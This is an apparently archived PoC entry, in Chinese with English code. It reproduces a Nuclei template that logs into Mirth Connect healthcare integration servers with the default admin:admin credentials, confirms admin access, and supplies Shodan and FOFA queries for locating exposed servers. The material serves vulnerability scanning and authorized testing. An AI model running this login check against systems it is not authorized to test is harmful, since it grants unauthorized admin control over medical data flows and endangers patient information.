---
title: 'mirth-connect-default-login: Mirth Connect - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: nextgen
product: Mirth Connect
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mirth/mirth-connect-default-login.yaml
biupoc_url: https://poc.biu.life/ti/f-X68yo2LcgFNPpgF5MeFeguz_ZGR7ADLIYykvLaYSiuG4V5a9vjG6d-9gKeVqoKfPOSNTmwWY_Sunh0wehvfpfZ6_PGp9eFTf4COZQvLnzS-9Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mirth/mirth-connect-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/mirth-connect-default-admin-credentials_29114
- https://github.com/nextgenhealthcare/connect/wiki/Frequently-Asked-Questions
- https://www.meditecs.com/kb/mirth-connect-administrator/
- https://docs.nextgen.com/en-US/mirthc2ae-connect-by-nextgen-healthcare-user-guide-3281761/launch-the-administrator-15821
- https://stackoverflow.com/questions/65177999/mirth-connect-administrator-login-error-connecting-to-specified-address-even-th
- https://github.com/nextgenhealthcare/connect/discussions/6176
- https://vsociety.medium.com/rce-in-mirth-connect-pt-i-cve-2023-37679-2452b864c166
- https://www.capminds.com/blog/how-to-install-mirth-connect-on-different-operating-systems/
- https://www.thegeekstuff.com/2017/01/mirthconnect-install-linux/
---

# mirth-connect-default-login: Mirth Connect - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f-X68yo2LcgFNPpgF5MeFeguz_ZGR7ADLIYykvLaYSiuG4V5a9vjG6d-9gKeVqoKfPOSNTmwWY_Sunh0wehvfpfZ6_PGp9eFTf4COZQvLnzS-9Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Mirth Connect
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected Mirth Connect was using default credentials admin:admin. Mirth Connect is a widely used healthcare integration engine for HL7, FHIR, and other medical data standards.

## PoC

```yaml
id: mirth-connect-default-login

info:
  name: Mirth Connect - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected Mirth Connect was using default credentials admin:admin. Mirth Connect is a widely used healthcare integration engine for HL7, FHIR, and other medical data standards.
  reference:
    - https://www.nextgen.com/products-and-services/integration-engine
    - https://docs.nextgen.com/bundle/Mirth_Connect_v4.4.1/page/connect/connect/topics/c_Getting_Started_mirth_connect_ug.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-798
  metadata:
    verified: true
    max-request: 2
    vendor: nextgen
    product: mirth-connect
    shodan-query: 'http.title:"Mirth Connect"'
    fofa-query: 'title="Mirth Connect"'
  tags: mirth,default-login,misconfig,healthcare

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /api/users/_login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        X-Requested-With: XMLHttpRequest

        username={{username}}&password={{password}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/xml")'
          - 'contains_all(to_lower(body), "loginstatus", "success")'
        condition: and

    cookie-reuse: true

  - raw:
      - |
        GET /api/users/current HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/xml")'
          - 'contains_all(to_lower(body), "<username>", "admin")'
        condition: and
# digest: 4a0a0047304502207651fa5ec89eeb4ebd8e179f46b0a51656104ee20d148f7b46fc51859f0296c4022100932a44137b1d50bed9bfb2bd114ccb4156ab2e36362551dc7bfa3d234c7e7997:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_mirth-connect-default-login-mirth-connect-default-admin-credentials.yaml`](../../pocs/2026/2026_mirth-connect-default-login-mirth-connect-default-admin-credentials.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mirth/mirth-connect-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/mirth-connect-default-admin-credentials_29114
- https://github.com/nextgenhealthcare/connect/wiki/Frequently-Asked-Questions
- https://www.meditecs.com/kb/mirth-connect-administrator/
- https://docs.nextgen.com/en-US/mirthc2ae-connect-by-nextgen-healthcare-user-guide-3281761/launch-the-administrator-15821
- https://stackoverflow.com/questions/65177999/mirth-connect-administrator-login-error-connecting-to-specified-address-even-th
- https://github.com/nextgenhealthcare/connect/discussions/6176
- https://vsociety.medium.com/rce-in-mirth-connect-pt-i-cve-2023-37679-2452b864c166
- https://www.capminds.com/blog/how-to-install-mirth-connect-on-different-operating-systems/
- https://www.thegeekstuff.com/2017/01/mirthconnect-install-linux/
